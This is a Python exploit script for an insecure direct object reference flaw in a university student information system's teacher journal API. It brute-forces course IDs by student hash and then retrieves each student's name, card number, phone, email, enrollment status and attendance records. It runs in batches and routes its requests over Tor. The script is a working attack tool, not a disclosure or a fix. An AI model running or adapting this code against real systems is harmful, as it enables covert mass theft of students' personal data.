#!/usr/bin/env python3
"""
sisi_student_read.py — cross-student PII + journal reader (IDOR, 2026-09-15).

Broken access control on the teacher journal API (teach-sisi.num.edu.mn/api):

  GET /journal/getStudentJournal?priv_hash=<ANY>&acid=<n>&studentId=<STUDENT_PRIV_HASH>
      -> that student's attendance journal for course `acid`: every lesson
         entry with `oid` + `odate` + `ovalue`, plus teacherPrivHash, groupId,
         schedId, studentCnt.  Empty `[]` when the student is not in `acid`.
      -> the ONLY key is `studentId`; `priv_hash` is decorative.

  GET /journal/getStudentDetail?priv_hash=<ANY>&acid=<n>&groupid=<n>&studentId=<STUDENT_PRIV_HASH>
      -> the student's full PII record (name, cardNr, program, unit, phone,
         email, status) + every enrolled schedule component (all their courses).
      -> keyed by `studentId`; needs any (acid, groupid) pair the student is in.

So a student priv_hash is enough: brute-force the ~1 150 known 2026/1 acids
through getStudentJournal until one returns data, then read the full record.

This tool does that.  Read-only.  No writes.  Ghost/Tor.

Usage:
    python3 sisi_student_read.py --own                 # prove it on your own record
    python3 sisi_student_read.py --hash <UUID>         # one student (brute-forces the course)
    python3 sisi_student_read.py --hash <UUID> --json  # raw JSON
    python3 sisi_student_read.py --file hashes.txt     # batch (one UUID/line)
"""
import argparse
import json
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
import ghost

ROOT = Path(__file__).parent
TEACH = "https://teach-sisi.num.edu.mn/api/journal"
CATALOG = ROOT / "acid_catalog.jsonl"


def load_acids():
    """Every distinct 2026/1 acid from the catalog (the brute-force key space)."""
    acids = []
    seen = set()
    if CATALOG.exists():
        for line in open(CATALOG):
            try:
                r = json.loads(line)
            except Exception:
                continue
            for g in r.get("groups") or []:
                for s in g.get("scheds") or []:
                    a = s.get("acid")
                    if a and a not in seen:
                        seen.add(a)
                        acids.append(a)
    return acids


def _get(sess, H, ep, **params):
    r = sess.get(f"{TEACH}/{ep}", params=params, headers=H, timeout=20)
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, r.text


def find_course(sess, H, priv_hash, acids, first_only=True):
    """Scan acids through getStudentJournal; collect every non-empty hit."""
    hits = []
    for i, acid in enumerate(acids):
        st, j = _get(sess, H, "getStudentJournal", priv_hash="x", acid=acid,
                     studentId=priv_hash)
        if st == 200 and isinstance(j, list) and j:
            hits.append({"acid": acid, "groupid": j[0].get("groupId"),
                         "schedid": j[0].get("schedId"), "tried": i + 1,
                         "raw": j})
            if first_only:
                break
        if i and i % 200 == 0:
            print(f"   … tried {i}/{len(acids)} acids ({len(hits)} hits)", flush=True)
    return hits


def read_student(sess, H, priv_hash, acids, first_only=True):
    out = {"priv_hash": priv_hash, "detail": None, "journal": []}
    hits = find_course(sess, H, priv_hash, acids, first_only=first_only)
    if not hits:
        out["error"] = "no enrolled course found in the acid catalog"
        return out
    first = hits[0]
    out["first_hit"] = {"acid": first["acid"], "groupid": first["groupid"],
                        "schedid": first["schedid"], "acids_tried": first["tried"],
                        "courses_found": len(hits)}
    st, detail = _get(sess, H, "getStudentDetail", priv_hash="x",
                      acid=first["acid"], groupid=first["groupid"], studentId=priv_hash)
    if st == 200 and isinstance(detail, dict):
        out["detail"] = detail
    for hit in hits:
        for rec in hit["raw"]:
            out["journal"].append({
                "acid": rec.get("acId"), "course": rec.get("courseIndex"),
                "group": rec.get("groupId"), "sched": rec.get("schedId"),
                "teacher": rec.get("teacherName"),
                "teacherPrivHash": rec.get("teacherPrivHash"),
                "studentCnt": rec.get("studentCnt"),
                "days": len(rec.get("attendances") or []),
                "oids": [a.get("oid") for a in (rec.get("attendances") or [])],
            })
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--own", action="store_true", help="use your own sih from auth_data.json")
    ap.add_argument("--hash", default="", help="student priv_hash (UUID)")
    ap.add_argument("--file", default="", help="file of priv_hashes, one per line")
    ap.add_argument("--json", action="store_true", help="print raw JSON")
    ap.add_argument("--first-hit", action="store_true",
                    help="stop at the first enrolled course (fast; default scans all)")
    ap.add_argument("--out", default="", help="write results to this JSON file")
    args = ap.parse_args()

    targets = []
    if args.own:
        targets.append(json.loads((ROOT / "auth_data.json").read_text())["sih"])
    if args.hash:
        targets.append(args.hash.strip())
    if args.file:
        targets += [l.strip() for l in open(args.file) if l.strip()]
    if not targets:
        ap.error("need --own, --hash or --file")

    ghost.activate("tor")
    sess = ghost.session()
    auth = json.loads((ROOT / "auth_data.json").read_text())
    H = {"Authorization": f"Bearer {auth['access_token']}", "Content-Type": "application/json"}
    acids = load_acids()
    print(f"acid key space: {len(acids)} (from acid_catalog.jsonl)", flush=True)

    results = []
    for h in targets:
        print(f"── {h}", flush=True)
        t0 = time.time()
        res = read_student(sess, H, h, acids, first_only=args.first_hit)
        results.append(res)
        if "error" in res:
            print(f"   ✗ {res['error']}", flush=True)
            continue
        fh = res["first_hit"]
        print(f"   course hit: acid={fh['acid']} gid={fh['groupid']} "
              f"({fh['acids_tried']} acids tried, {time.time()-t0:.0f}s)", flush=True)
        d = res["detail"] or {}
        print(f"   name   : {d.get('lastName')} {d.get('firstName')}  ({d.get('cardNr')})",
              flush=True)
        print(f"   program: {d.get('programName')} [{d.get('programIndex')}] "
              f"{d.get('unitName')}", flush=True)
        print(f"   contact: {d.get('phoneNumber')} / {d.get('numMailAddress')}", flush=True)
        print(f"   status : {d.get('status')} — {d.get('statusReason')}", flush=True)
        for j in res["journal"]:
            print(f"   └ {j['course']} acid={j['acid']} gid={j['group']} "
                  f"sched={j['sched']} {j['teacher']} days={j['days']} "
                  f"oids={j['oids'][:4]}…", flush=True)
        if args.json:
            print(json.dumps(res, ensure_ascii=False, indent=1), flush=True)
        time.sleep(0.3)

    if args.out:
        Path(args.out).write_text(json.dumps(results, ensure_ascii=False, indent=1))
        print(f"\n→ {args.out}", flush=True)


if __name__ == "__main__":
    main()
